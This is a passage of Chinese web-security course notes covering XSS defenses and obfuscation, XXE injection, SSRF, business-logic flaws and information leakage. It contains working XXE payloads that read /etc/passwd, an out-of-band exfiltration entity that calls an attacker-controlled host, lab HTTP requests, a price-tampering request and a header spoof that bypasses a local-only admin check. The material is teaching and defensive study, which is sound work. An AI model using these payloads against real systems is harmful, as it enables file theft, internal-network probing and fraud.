| **Efficiency** | 根据注入的 payload 及其响应内容生成的评分，代表该 payload 实现 XSS 攻击的**成功率** | 越高越好；**> 90 判定为成功** |

> [!tip] 为什么与 sqlmap 相似
> 原文点明："这和我们之前学习的 sqlmap 非常类似，因为它们本质上其实都是**注入检测工具**。" —— 注入检测工具的通用骨架是：**识别参数 → 探测 WAF → 生成 payload → 排序 → 发送并比对响应 → 阈值判定**。

#### XSS 防御方案：总体思路（p285）

> [!abstract] 一句话总纲
> "对 XSS 攻击的防御思路可以概括为一句话：**对输入参数进行过滤拦截，对输出内容进行处理**。"

#### 对输入参数的过滤（p285-p286）

| 方案 | 做法 | 示例 | 优点 | 局限（必背） |
| --- | --- | --- | --- | --- |
| **黑名单过滤** | 判断输入内容中是否有黑名单内容，有则拒绝处理 | 黑名单设为 `<`、`>`、`script`、`\` 等 | 可有效拦截一些 XSS 注入负载，实现简单 | **不够全面**：很难把所有危险字符全部考虑到并禁用 |
| **白名单过滤** | 设定允许输入的字符 | 仅允许输入数字 | 可**百分百**限制 XSS 注入的发生 | 出于实际情况，**严格的白名单会让一些带有危险字符的正常输入被拦截**，同样存在局限性 |

> [!note] 复习要点
> 原文对两种方案的评价是**对称的**（各有局限），并非"白名单一定优于黑名单"。正确做法是：**能白名单就白名单，不能则用成熟库做上下文相关编码**，而不是自己写正则黑名单。

#### 对输出内容编码（p286）

**原理**：XSS 生效的原因除了输入之外，还有 **Web 应用将内容直接放到输出中**，导致 JavaScript 代码生效。针对这一点，可以将输出中的危险内容进行**编码**。

**编码映射（原样）**：

| 原字符 | 编码后 |
| --- | --- |
| `<` | `&lt` |
| `>` | `&gt` |

→ `<script>` 变为 `&ltscript&gt`，注入的 JavaScript 负载**无法生效**，可有效防御 XSS。

> [!warning] 原文笔误标注
> 原文写作 `&lt`、`&gt`（**缺少结尾分号 `;`**）。标准 HTML 实体应为 `&lt;`、`&gt;`。此处按原文保留，复习时请以标准写法为准。

#### 选择的使用标签 与 突变 XSS（p286）

**场景**：在一些博客网站中，用户的输入**需要包含 HTML 标签**，而允许输入 HTML 标签就会给 XSS 攻击可乘之机。

**经典处理方法**：将可能有害的 HTML 标签（例如 `<button>`）以及 JavaScript **过滤掉**，仅仅将用户输入的安全标签进行输出。

**但这个方案不完美** —— 可能导致**突变 XSS（Mutation XSS）**的发生。

> [!note] 突变 XSS 的形象比喻（原文）
> "就像我们小时候看过的僵尸片，里面的正常人类会因为被僵尸咬伤，导致自己也变为僵尸。突变 XSS 就和人变为僵尸的过程非常类似，它是因为**应用的处理问题，将不能引起 XSS 攻击的输入，转变为了一个有害的 payload**，从而引起 XSS 攻击。"

**示例（原样）**：

```html
# 正常输入
<listing>&lt;img src=1 onerror=alert(1) &gt;</listing>
# 突变为
<LISTING><img src=1 onerror=alert(1) ></LISTING>
```

**原理**：Web 应用允许 HTML 标签 `<listing>` 的输入，这本是个**安全的 HTML 标签**；但输入被 Web 应用**解析为了一个 XSS 语句**并成功发起 XSS，即所谓**突变型 XSS**。

> [!question] 读者追问（原文未答）
> 精选留言 **peter**（2022-02-17）Q3："`<listing>` 标签怎么突变为 XSS 的？'选择的使用标签'部分，`<listing>` 标签是怎么突变为 XSS 语句的。" —— **原文未附作者答复**，仅标注存疑。

#### XSS 缓解措施：CSP（p286-p287）

**定位**：当 XSS 攻击**绕过了我们所有的防御措施**后，还可以利用 **CSP（Content Security Policy，内容安全策略）** 去限制 XSS 的攻击行为，以减少 XSS 攻击的影响。它是**对抗 XSS 攻击的最后一道防线**。

**配置方式**：加上 Web 应用的响应头 **`Content-Security-Policy`**，并将其内容设置为想要实现的策略。

**示例策略（原样，原文被截断）**：

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'non
```

**效果**：这条 CSP 策略成功实现了对 Web 应用页面中内容的加载限制 —— **仅仅允许页面中的资源文件（例如图片、脚本）请求主页中的资源**，这样攻击者就**无法加载准备好的服务器中的恶意资源**，大大降低 XSS 的危害。

> [!question] 读者追问（原文未答）
> 精选留言 **peter**（2022-02-17）Q4："CSP 是怎么起作用的？'XSS 缓解措施'部分，CSP 的设置能否详细说明一下？" —— 原文未附详细说明，此处按正文结论整理：CSP 通过**白名单化的资源加载源**限制脚本/图片/对象的来源，从而使外链型 payload（如 `hook.js`、`keylogger.js`、外带 `img src`）失效。

#### 知识拓展：JavaScript 混淆技术（p287）

**原理与作用**：可以将一个非常明显的 JavaScript 转化为**一堆乱码**；神奇的是这串乱码和特征明显的 JavaScript 语句**具有一样的功能**。这样攻击者就可以把一个很容易被**黑名单、白名单以及 WAF** 检测出来的负载，改为**难以被检测出来的负载**，从而成功发起 XSS 攻击。

**示例（原样）**：

```javascript
# 原始代码
<script>alert(1)</script>
# 混淆后的代码
[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]][([][(![]+[
```

> [!warning] 原文截断 + 关联
> 混淆后代码在原文中被 PDF 换行截断（与第 19 讲 p238 的"编码及混淆"示例是**同一段代码**，两处均未给出完整内容）。这类技巧即 **JSFuck** 风格编码：只用 `[]`、`()`、`+`、`!` 等少数符号构造任意 JS。这正解释了**为什么黑名单防不住 XSS**——黑名单只能匹配"长得像攻击"的字符串，而混淆可以把同一个语义变成任意形状。
> 另：精选留言 **clay**（2022-02-16）建议老师在拓展类知识点加推荐阅读博客（如混淆方法介绍过简），**原文未附作者答复**。

#### 总结与思考题（p287-p288）

- 检测：XSStrike → 判断 WAF → 测试参数 → 生成 payload → Confidence（0-10）排序 → Efficiency（>90 判成功）；
- 防御：黑名单检测、白名单检测、输出编码、使用标签的选择（各有优缺点，且标签过滤会引入突变 XSS）；
- 缓解：CSP 是最后一道防线，用于限制攻击者行为；
- 拓展：JS 混淆让"防不胜防"。

> [!question] 思考题（原文）
> "你可以想一想**黑名单检测如何避免混淆后的 JavaScript 代码注入？**"
> → 原文未给出标准答案。可结合本讲内容自答：单纯黑名单很难避免（因为混淆空间无限）；可行的方向是——① **不依赖载荷特征**，改为**上下文相关的输出编码**（这是根本解）；② 输出端使用经过安全加固的 HTML 净化库（如 DOMPurify），在**解析后的 DOM 层面**而非字符串层面做过滤，从而让"解析后等价"的混淆载荷同样被识别；③ 配合 CSP 限制外链执行。

### 24｜资源注入：攻击方式为什么会升级？（p290）

> [!abstract] 本讲主线
> 标题里的"升级"指的是：Web 开发者为了便于数据管理，把**数据内容与前端设计分离**，于是 XML 成为通用的数据载体；而当"数据格式"本身具备**引用外部资源**的能力（DTD 外部实体）时，注入的目标就从"解释器里的语句"升级为"**解释器能触碰到的资源**"——本地文件、内网服务。本讲 = XML 基础 → DTD → 实体 → XXE 原理 → 三类危害 → bwapp 实战 → 防御。

#### 为什么引入 XML（p290）

| 维度 | 内容 |
| --- | --- |
| 全称 | XML = **eXtensible Markup Language**，**可扩展标记语言** |
| 定位 | **仅仅被设计用来传输和存储数据**，**不负责数据的显示**（这是与 HTML 的关键区别） |
| 价值 | 被广泛应用于各种 Web 应用，为数据的读取提供极大便利；Web 开发者用它把**数据内容和前端设计分开**，方便管理与维护 |
| 安全代价 | XML 带来的安全问题主要是 **XML 外部实体注入（XXE，XML external entity injection）** |

#### XML 可扩展标记语言基础（p291-p292）

**示例 1：属性写法（原文原样）**

```xml
# 这是XML声明。
<?xml version="1.0" encoding="ISO-8859-1"?>
# 接下来开始了对存储数据的描述，它的根元素为`note`。
<note date="2022/02/08">
 <to>LiYang</to>
 <from>WangHua</from>
 <heading>Email</heading>
 <body>Welcome to China!</body>
</note>  
```

- 第一行是 **XML 声明**，定义 **XML 版本（1.0）** 与 **编码（ISO-8859-1）**；
- `note` 是**根节点**；根节点下的 `<to>`、`<from>` 等标签名可**自由设定**，标签中夹的内容即对应数据；
- `note` 标签中的 `date` 是**属性**。

**示例 2：改后的规范写法（原文原样）**

```xml
# 这是XML声明。
<?xml version="1.0" encoding="ISO-8859-1"?>
# 接下来开始了对存储数据的描述，它的根元素为`note`。
<note id="1">
 <date>2022/02/08</date>
 <to>LiYang</to>
 <from>WangHua</from>
 <heading>Email</heading>
 <body>Welcome to China!</body>
</note>  
```

> [!tip] 为什么示例 2 更规范（原文结论）
> **数据本身应存储为元素**，**属性主要用来记录数据的元数据**（例如数据的编号）。所以 `date` 从属性改为元素、新增 `id="1"` 作为元数据，更符合规范。

**XML 的形式要求（4 条，必背）**：

| # | 要求 | 说明 |
| --- | --- | --- |
| 1 | **必须有根元素** | 上例中 `note` 即为根元素 |
| 2 | **必须有闭合标签** | 有了 `<date>` 就必须有 `</date>`，且**字母大小写一致** |
| 3 | **必须被正确嵌套** | 标签不能交叉 |
| 4 | **属性值必须加引号** | — |

#### DTD 文档类型定义（p292-p293）

**作用**：DTD 用于**定义 XML 文档的合法构建方式**。

**内部 DTD 示例（原文原样）**

```dtd
<!DOCTYPE note [
 <!ELEMENT note (date,to,from,heading,body)>
 <!ELEMENT date    (#PCDATA)>
 <!ELEMENT to      (#PCDATA)>
 <!ELEMENT from    (#PCDATA)>
 <!ELEMENT heading (#PCDATA)>
 <!ELEMENT body    (#PCDATA)>
]> 
```

- 第一行定义这是对**哪种类型的根元素**的限制（此处为 `note`）；
- 然后规定该节点下有哪些**子标签**，并对每个标签的内容进行定义，示例中将每个标签内容规定为 **`#PCDATA`（解析字符数据）**。

**外部 DTD 引用（原文原样）**

```dtd
<!DOCTYPE note SYSTEM "http://www.example.com/example.dtd">
#其中 example.dtd文件为
<!ELEMENT note (to,from,heading,body)>
<!ELEMENT to (#PCDATA)>
<!ELEMENT from (#PCDATA)>
<!ELEMENT heading (#PCDATA)>
<!ELEMENT body (#PCDATA)>
```

> [!warning] 安全隐患提示（原文原话）
> "这段代码引入了外部 DTD 文件，**这里是一个安全隐患**。"

**DTD 实体 = XXE 的罪魁祸首**

**内部实体声明（原文原样）**

```xml
<?xml version="1.0"?>
<!DOCTYPE example [
#<!ENTITY 实体名称 “实体的值”>
<!ENTITY to "LiHua">
]>
<example>&to;</example>
```

- DTD 实体是**用于定义引用普通文本或特殊字符的快捷方式的变量**；
- 上例定义实体 `to`，值为 `LiHua`，XML 语句中用 **`&to;`** 调用；
- 这是**内部实体**，因为实体的值已经写在 XML 语句中。

**外部实体声明（原文原样）**

```dtd
#<!ENTITY 实体名称 SYSTEM "URI">
<!ENTITY to SYSTEM "http://example.com/example.dtd">
```

> [!danger] 核心结论
> 原文："这个功能就是我们今天所讲的 **XXE 的罪魁祸首**，攻击者就是通过 **DTD 外部实体声明**来实现外部实体注入的。"

#### XML 外部实体注入的产生原因与载荷（p293-p295）

**形态 1：直接外部实体读文件（原文原样）**

```xml
<!DOCTYPE a [
    <!ENTITY b SYSTEM "file:///etc/passwd">
]>
<c>&b;</c>
```

**触发条件**：页面**解析了 `<c>` 标签的内容并将它输出在 Web 页面上** → 攻击者即可读取到隐私文件 `passwd` 的内容。

**形态 2：引入外部 DTD 文件（原文原样）**

```xml
<?xml version="1.0"?>
<!DOCTYPE a SYSTEM "http://evial_ip.com/evil.dtd">
<c>&b;</c>
```

```dtd
# evil.dtd 的内容
<!ENTITY b SYSTEM "file:///etc/passwd">
```

> [!warning] 原文笔误标注
> 外部 DTD 地址写作 `http://evial_ip.com/evil.dtd`，其中 **`evial` 应为 `evil`**（拼写错误），按原文保留。

**形态 3："套娃"——参数实体引用外部 DTD 再引入外部实体（原文原样）**

```xml
<?xml version="1.0"?>
<!DOCTYPE a [
   <!ENTITY % d SYSTEM "http://example.com/example.dtd">
   %d;
]>
<c>&b;</c>
#example.dtd的内容为
<!ENTITY b SYSTEM "file:///etc/passwd">
```

**解析过程**：注意这里的 **`%d` 是一个参数实体**。Web 应用解析该 XML 时，会先把 `%d` 的值设置为 `example.dtd` 中的内容，然后**调用 `%d`**，将 `example.dtd` 的运行结果赋予 `b`，再将它输出到标签 `<c>` 中。

> [!note] 三种形态的区别（复习对比）
> - 形态 1：**内联**实体声明，适用于 DTD 内部声明未被过滤的场景；
> - 形态 2：**外部 DTD 文件**整体引入，适用于内联 `<!ENTITY` 被过滤的场景；
> - 形态 3：**参数实体** `%d` 间接展开，是"套娃"，用于绕过对通用实体的检测，也是**盲注外带**的基础（见下文）。

#### XXE 的危害（p295-p296）

两类主要危害：**隐私文件获取**、**发起 **SSRF** 攻击**。

##### 危害一：隐私文件获取 与 XXE 盲注（p295-p296）

**关键前提**：之前的示例默认了页面会将设置的 XML 内容输出；**但实际上 Web 应用往往不会输出注入的 XML 内容**，这时就是 **XXE 盲注**，需要借助技巧把文件内容展示出来。

**方案 A：带外（OOB）外带（原文原样）**

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://web-attacker.com/?x=...
%eval;
%exfiltrate;
```

**原理**：将获取到的数据**通过 GET 方式发送到攻击者的服务器**，攻击者查看服务器接收到的请求即可获取想要的数据。

**方案 B：利用报错信息输出（原文原样）**

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

**原理**：引入 `error` 参数，XML 会去访问一个**不存在的文件**导致错误产生，并把错误信息给 `eval`；由于文件路径中**包含了需要的数据 `file`**，就会导致 Web 应用**显示出错信息，并且其中包含我们需要的数据**。

**示例输出（原文原样）**

```text
java.io.FileNotFoundException: /nonexistent/root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
```

> [!tip] 载荷拆解
> - `&#x25;` 是 **`%` 的 HTML/XML 实体编码**，用于在嵌套实体中"延迟"生成 `%`，绕过解析器的直接检查；
> - `file:///nonexistent/%file;` 中 `%file;` 会被展开为 `/etc/passwd` 的内容，拼进一个必然不存在的路径 → **触发 FileNotFoundException 并回显内容**。这是 XXE 盲注最经典的构造。

##### 危害二：XXE 发起 SSRF 攻击（p296）

**定义**：SSRF 即**服务端请求伪造**。

**载荷（原文原样，被截断）**

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://internal.vulnerable-website.com/"> ]>
```

**原理**：Web 应用在解析它的时候，会**向其中的链接发出请求**，并且**这个请求是由被攻击 Web 应用的服务器所发送的**，这就是 SSRF 攻击。

**作用**：可以利用它**判断 Web 应用服务器内网地址的开启情况**——只需将链接改为服务器的内网地址，根据响应内容即可判断内网地址是否开放，**这会对内网的安全产生威胁**。

> [!info] 关联记忆
> XXE → SSRF 是"**协议切换**"：`file://` 读本地文件，`http://` 探测/访问内网服务。二者共用同一个注入点（外部实体 URI），这正是本讲标题"攻击方式为什么会升级"的答案——**注入载体的能力边界决定了攻击的升级空间**。

#### 实战演练：bwapp 靶场（p296-p298）

**步骤 1：修改靶场源码（原文原样）**

需要将 bwapp 靶场中 `xxe-2.php` 文件里的 `$xml` 值改为：

```php
$xml = simplexml_load_string($body,'SimpleXMLElement',LIBXML_NOENT);
```

> [!warning] 关键安全点
> `LIBXML_NOENT` 这个标志会**替换实体**（substitute entities）。如果缺少它，实体不会被展开，XXE 也就无法生效。这是 PHP 侧 XXE 可复现与否的关键开关。

**步骤 2：抓包识别数据格式**

页面有一个按钮 **Any bugs?**，点击无反应 → 打开 BurpSuite 捕获请求：

```http
POST /xxe-2.php HTTP/1.1
Host: 127.0.0.1
Content-Length: 59
sec-ch-ua: "Chromium";v="95", ";Not A Brand";v="99"
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
sec-ch-ua-platform: "macOS"
Content-type: text/xml; charset=UTF-8
Accept: */*
Origin: http://127.0.0.1
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1/xxe-1.php
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: security_level=0; PHPSESSID=847jvmklugetdus5u1on5b92v6
Connection: close
<reset><login>bee</login><secret>Any bugs?</secret></reset>
```

**检测线索**：观察到 **`Content-type` 的值为 `text/xml`**，由此可分析出下面的数据为 **XML 数据**，于是可以尝试进行 XXE 攻击。

**步骤 3：构造载荷并读取 `1.txt`（原文原样）**

```http
POST /xxe-2.php HTTP/1.1
Host: 127.0.0.1
Content-Length: 178
sec-ch-ua: "Chromium";v="95", ";Not A Brand";v="99"
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
sec-ch-ua-platform: "macOS"
Content-type: text/xml; charset=UTF-8
Accept: */*
Origin: http://127.0.0.1
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1/xxe-1.php
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: security_level=0; PHPSESSID=847jvmklugetdus5u1on5b92v6
Connection: close
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE reset[
<!ENTITY Info SYSTEM "http://127.0.0.1/1.txt">
]>
<reset><login>&Info;</login><secret>Any bugs?</secret></reset>
```

**步骤 4：结果** → `1.txt` 中的内容已经被显示在响应中，XXE 攻击成功。

**通用检测步骤小结**：
1. 找 **XML 数据入口**（`Content-Type: text/xml` / `application/xml`、`.ashx`、SOAP、SVG/Excel 上传等）；
2. 提交一个**带内部实体**的 XML，看实体是否被展开（回显新值即存在解析）；
3. 换成 **`file://`** 读已知文件（如 `/etc/passwd`、Windows 下 `c:/windows/win.ini`）；
4. 无回显 → 转**盲注**（OOB 外带 或 报错回显）；
5. 换 `http://` 探测内网 → 转 **SSRF**。

#### 总结与思考题（p298-p299）

- XXE 根因：**XML 代码注入导致的 DTD 对外部实体的定义**，从而获取隐私文件或发起服务端请求伪造；
- 学习路径：XML 基础语法 → DTD 文档类型定义 → **实体定义问题（XXE 主因）** → 漏洞成因 → 实战。

> [!question] 思考题（原文）
> "你知道有什么防范 XXE 攻击的措施吗？"
> → 精选留言 **DoHer4S**（2022-02-18）给出完整答案，可直接作为答题模板：
> 1. **防范 XXE 最安全的方式就是完全禁用 DTD（External Entities）**；
> 2. XXE 不仅仅会造成 **SSRF**，还会造成对 XML 解析器的 **DoS 攻击**，比较著名的就是 **Billion Laughs 攻击**（亿笑攻击）；
> 3. 还可以通过 **JSON 文件代替 XML 文件**、使用**输入白名单检测**、**API 安全网关**、**WAF 攻击检测**等其他方式。

## 第五篇 业务逻辑、信息暴露与账户体系（讲 25-27，p301-p348）

> [!abstract] 本篇主线
> 攻击面从"语法层注入"转向"**语义层与设计层的错误假设**"：业务逻辑漏洞（开发者对用户行为的错误预期）、包含敏感信息的报错（非预期操作导致信息暴露）、用户账户安全（OAuth / 访问控制 / 身份验证）。共同点：**没有一行"恶意代码"，只有"错误的设计"**，因此扫描器难以发现，是人工测试的主战场。

### 25｜业务逻辑漏洞：好的开始是成功的一半（p301）

> [!abstract] 本讲主线
> 定义 → 原因 → 影响 → 两个实例 → 抵御方法。核心论断：**业务逻辑漏洞的根因是"开发者对用户行为做了合法预期设想，并按这个预期做安全设计"**；一旦攻击者做出预期之外的操作，就会出问题。

#### 引入案例：超市换标签（p301）

杭州一名男子在超市购物时，将**昂贵商品的标签替换为便宜商品的标签**，从而把 **6000 余元**的商品仅仅花了 **48 元**买回家。

**得手原因**：超市的**业务逻辑存在漏洞**——允许男子修改商品上的标签。

> [!note] 类比到 Web
> 原文由此引出："事实上，在 Web 应用中也是有逻辑漏洞存在的，这些漏洞也会给 Web 应用带来巨大的损失。"

#### 业务逻辑漏洞的定义（p302）

**定义**：当开发者在设计一个 Web 应用时，**没有进行充分的考虑**，导致 Web 应用的**逻辑设计不够充分**，就容易导致业务逻辑漏洞的产生。

#### 实例一：购物网站改单价（p303-p305）

**场景**：某购物网站一件衣服价格十分昂贵，需要 **1337 美元**；可以输入购买数量，点击 **Add to cart** 添加到购物车。

**用 BurpSuite 拦截到的加入购物车报文（原文原样，节选关键行）**：

```http
POST /cart HTTP/1.1
Host: acf51f0c1eaff6e6c0f28fae00f80084.web-security-academy.net
Cookie: session=R4pFnL8mM0tsrGHnit3y3ZdPgYQd9n1B
Content-Length: 50
Cache-Control: max-age=0
Sec-Ch-Ua: "Chromium";v="95", ";Not A Brand";v="99"
...
Content-Type: application/x-www-form-urlencoded
...
productId=1&redir=PRODUCT&quantity=10&price=133700
```

**关键发现**：报文中**不仅可以输入数量，甚至还可以输入产品的价格**（`price=133700`，单位为分，即 1337 美元）。

**攻击载荷**：将 `price` 改为 `1` → 由于价格单位按**分**计算，购物车中产品价格变为 **1 美分** → 用极便宜的价格买到昂贵商品。

> [!danger] 根本原因（必背）
> 1. 漏洞的**根本原因在于允许用户修改单价**；
> 2. 虽然 Web 应用的**前端页面没有修改单价的选项**，但攻击者可以通过 **BurpSuite** 之类的软件去修改；
> 3. 开发者**错误地认为"只要前端页面无法修改单价就行"**——这是典型的**对客户端的过度信任**。

**抽象后的定义（原文结论）**：究其根本原因是，**开发者会对用户的行为做一些合法的预期设想，然后根据这个预期来进行安全设计和响应**；一旦攻击者进行一些**开发者意想不到的操作**，就很容易导致问题的发生。

#### 为什么业务逻辑漏洞难以被工具发现（p305）

| 特点 | 说明 |
| --- | --- |
| **非常多样化** | 与**应用本身的功能和类型**相关 |
| **鉴别困难** | 需要一定的**业务知识** |
| **扫描器失效** | 很难用漏洞探测工具进行检测 |
| **结果** | 业务逻辑漏洞成为一些**漏洞测试员的主要工作内容** |

> [!tip] 职业向结论
> 这条解释了为什么"业务逻辑漏洞"在渗透测试岗位中价值最高——它不能被自动化替代。对应到本笔记第 34-36 讲的自动化议题：自动化能覆盖语法层，**语义层仍需人**。

#### 业务逻辑漏洞的原因（p305-p306）

**一句话原因**：**Web 应用的设计者和开发者对用户的行为做出了错误的假设**，这个假设使得 Web 应用**对于用户的输入验证不够充分**。

**典型链条**：

```text
开发者假设"用户只会通过浏览器上传数据"
   → 把输入验证放到前端处理
   → 攻击者用 BurpSuite 等拦截代理软件轻松绕过输入检测
   → 攻击者做出预期之外的操作
   → 应用无法安全处理这些操作
   → 漏洞发生
```

**推论**：在**业务逻辑复杂的 Web 应用**中，很容易出现业务逻辑漏洞。

#### 业务逻辑漏洞的影响（p306）

**总原则**：影响范围**很广很杂**，但很多逻辑漏洞攻击都可能对整个 Web 应用造成**很严重的后果**；**从根本上讲，业务逻辑漏洞产生的影响与它的功能有关**。

| 漏洞所在功能 | 典型影响 |
| --- | --- |
| **登录授权机制** | **数据泄漏**；攻击者可**权限提升**或**绕过登录验证**，获得敏感数据 |
| **经济交易** | 允许攻击者**窃取资金**或进行**欺诈行为**，导致很多经济损失 |
| 其他 | 有的逻辑漏洞**无法让攻击者直接受益**，但会对业务造成负面影响，例如**影响正常用户的使用** |

#### 实例二：银行转账的负数金额（p306-p307）

**漏洞代码（原文原样）**：

```php
$transferAmount = $_POST['amount'];
$currentBalance = $user->getBalance();
if ($transferAmount <= $currentBalance) {
  // Complete the transfer
} else {
  // Block the transfer: insufficient funds
}
```

**分析**：
- 这是一个银行转账应用，用户通过 **POST 方式上传转账金额**；
- 代码判断了转账金额是否超出余额：余额支持则交易，否则拒绝交易——**这是一个正确的逻辑**；
- **但如果攻击者将 `amount` 设置为负值**，那么 `负数 <= 余额` 恒成立 → 交易被放行 → **攻击者会收到它的绝对值的金额**。

**根因**：**应用没有做好对异常输入的处理**（未校验负数/非数值/超范围值）。

#### 业务逻辑漏洞的抵御（p307）

**两个关键（必背）**：

| # | 关键 | 展开 |
| --- | --- | --- |
| 1 | **确保应用的开发者和测试者理解应用的功能** | 确保开发者和测试者**完全理解开发时做出的假设输入**，以及**应用在不同情形下进行的响应**，这可以帮助团队**尽早发现逻辑漏洞** |
| 2 | **避免开发者对用户的行为以及应用其他部分的行为做出错误的预期** | 明确自己对应用输入作出的**预期假设**，并执行**必要的逻辑验证**去判断输入是否符合预期，**在将所有的输入经过验证之后才予以使用** |

**发现一个漏洞之后的正确姿势**：分析 Web 应用中存在的逻辑缺陷 → 帮助发现应用的**其他弱点** → 把发现的弱点**统统解决掉**，让业务逻辑更加安全。

#### 总结与思考题（p307-p308）

- 定义：开发者设计 Web 应用时考虑不充分 → 逻辑设计不够充分 → 安全问题；
- 原因：设计者**对用户行为作出错误预期** + **输入限制不到位** → 处理预期外输入时做出错误处理；
- 影响：与功能相关（授权机制 → 数据泄漏，交易 → 经济损失）；
- 两类实例的成因：**过度信任客户端验证**、**错误处理非预期输入**；
- 抵御：**两个关键**（理解功能 + 不做错误预期）。

> [!question] 思考题（原文）
> "你能想出一个其他的业务逻辑漏洞示例吗？" —— 原文未附留言答复。

### 26｜包含敏感信息的报错：将安全开发标准应用到项目中（p309）

> [!abstract] 本讲主线
> 信息泄露漏洞四部分：**定义 → 示例 → 原因 → 防御方案**，并强调把结论落到**安全开发标准**里。四类示例：`robots.txt`、备份文件、报错信息、非必要敏感信息展示；三类成因：调试信息漏删、页面配置不当、不安全设计。

#### 信息泄露漏洞的定义（p310）

**定义**：当攻击者**恶意发起一些 Web 应用设计者预期之外的操作**，使得 Web 应用**无意地将一些敏感信息展示给攻击者**，这就是信息泄露漏洞。

**敏感信息的三类内容**：

| 类型 | 危险之处 |
| --- | --- |
| **其他用户的隐私信息** | 非常危险 |
| **敏感的商业信息** | 非常危险 |
| **Web 网站的技术细节** | 同样重要——攻击者很可能**借助这些信息实现对这个 Web 应用的恶意攻击行为** |

#### 信息泄露的四类示例（p310-p314）

##### ① `robots.txt` 信息泄露（p310-p311）

- `robots.txt` 用来**限制整个站点的搜索引擎访问情况**，即设置哪些内容可以被访问、哪些不可以；
- **触发条件**：如果在这个文件中**包含了用户不可见目录的信息、结构以及内容**，攻击者访问该文件即可获取这些隐私信息；
- 示例：某 Web 应用的目录信息下，存在 **`images`、`content`** 等不允许被访问的文件夹。

##### ② 备份文件信息泄露（p311-p312）

**成因**：Web 应用管理者在更新 Web 应用时**很可能将网页内容进行备份**；如果出于方便**直接把备份文件放到网站目录下**，并且**没有对它进行访问控制的设置**，攻击者就可以直接访问这个文件名来获取备份文件。

**攻击者如何知道文件名**：攻击者**不知道具体备份文件名**，而是利用一个**常见备份文件名的字典文件**来进行**枚举测试**；**如果备份文件名很简单**，攻击者就很可能成功获取。

**备份文件名字典示例（原文原样）**：

```text
/2022.zip
/a.zip
/old.zip
/web.zip
/1.zip
/a.zip
/2021.zip
/1.rar
......
```

> [!warning] 原文重复项
> 字典示例中 **`/a.zip` 出现两次**（第 2 行与第 6 行），按原文原样保留，属原文重复罗列。

**危害**：攻击者获取到备份文件就可以**获得网页的源代码**，更容易对 Web 应用进行分析，从而实施攻击行为。

##### ③ 报错信息泄露（p312-p314）

**场景**：购物信息网站，商品可点击 **View details** 查看详情；Web 应用通过 **GET 方式上传参数 `productId`**。

**触发步骤**：
1. 为了让页面显示出报错信息，将 `productId` 的值改为一个**字符类型**，例如 **`App`**；
2. 这样页面就可能出现**参数类型错误**；
3. 页面确实爆出了很多错误信息。

**危害**：错误页面中**包含了很多 Java 程序信息**，它们都属于 **Web 应用的技术细节**；**如果这些信息被泄露出去，会对网站的安全造成极大的威胁**。

> [!info] 关联记忆
> 这一示例与第 13 讲的**报错注入**同源：报错既是**攻击者的信息来源**，也是**一种数据外带通道**。区别在于报错注入是"故意构造错误以带出数据"，而这里是"错误处理配置不当被动泄露"。

##### ④ 非必要敏感信息泄露（p314）

**定义**：Web 应用将一些**较为敏感的信息非必要地展示给其他用户**。

**示例**：购物应用中，向商家购买商品，**商家只需要知道地址信息、联系方式**即可完成发货；但 Web 应用却把**身份证号码、银行卡账号**都展示给了商家。对商家而言这是**非必要的信息**，这就是非必要敏感信息泄露，**会对用户的账户安全产生威胁**。

#### 信息泄露漏洞的三类原因（p314-p316）

| # | 类型 | 说明 | 对应示例 |
| --- | --- | --- | --- |
| 1 | **开发者对调试信息的漏删** | 开发时写入调试信息以方便协作是**正确行为**；但部分开发者在**正式部署上线时忘记删除干净**，导致用户可以看到 | 调试信息残留 |
| 2 | **开发者没有正确配置 Web 页面**（更常见） | Web 页面出现错误时，会**详细展示出很多包含敏感信息的报错内容** | **飞狗（会飞的小狗）页面的报错** |
| 3 | **开发者的不安全设计**（最为普遍） | 设计本身埋下"提示性"信息，引导攻击者 | `admin` 目录的本地访问提示 |

**第三类的完整示例（p315-p316）**：

1. 用字典探测到该 Web 应用存在一个目录 **`admin`**；
2. 访问后发现页面提示"**这个页面仅允许本地用户访问**"；
3. 原文点评：这句话**就像一个间谍**，仿佛在告诉攻击者"只要伪装成本地用户就可以访问了"；
4. 按照"间谍"的提示，用 BurpSuite 拦截请求，并**添加配置 `X-Custom-IP-Authorization: 127.0.0.1`**，把自己伪造成为本地用户，绕过授权限制：

```http
GET /admin HTTP/1.1
Host: ac5c1f411f91c174c07f828d004100b8.web-security-academy.net
Cookie: session=A5X8EOtt3Wtp2QOAoWxnJYXfXd8NNWFm
Sec-Ch-Ua: "Chromium";v="95", ";Not A Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "macOS"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
#我们自己添加的IP信息。
X-Custom-IP-Authorization: 127.0.0.1
Connection: close
```

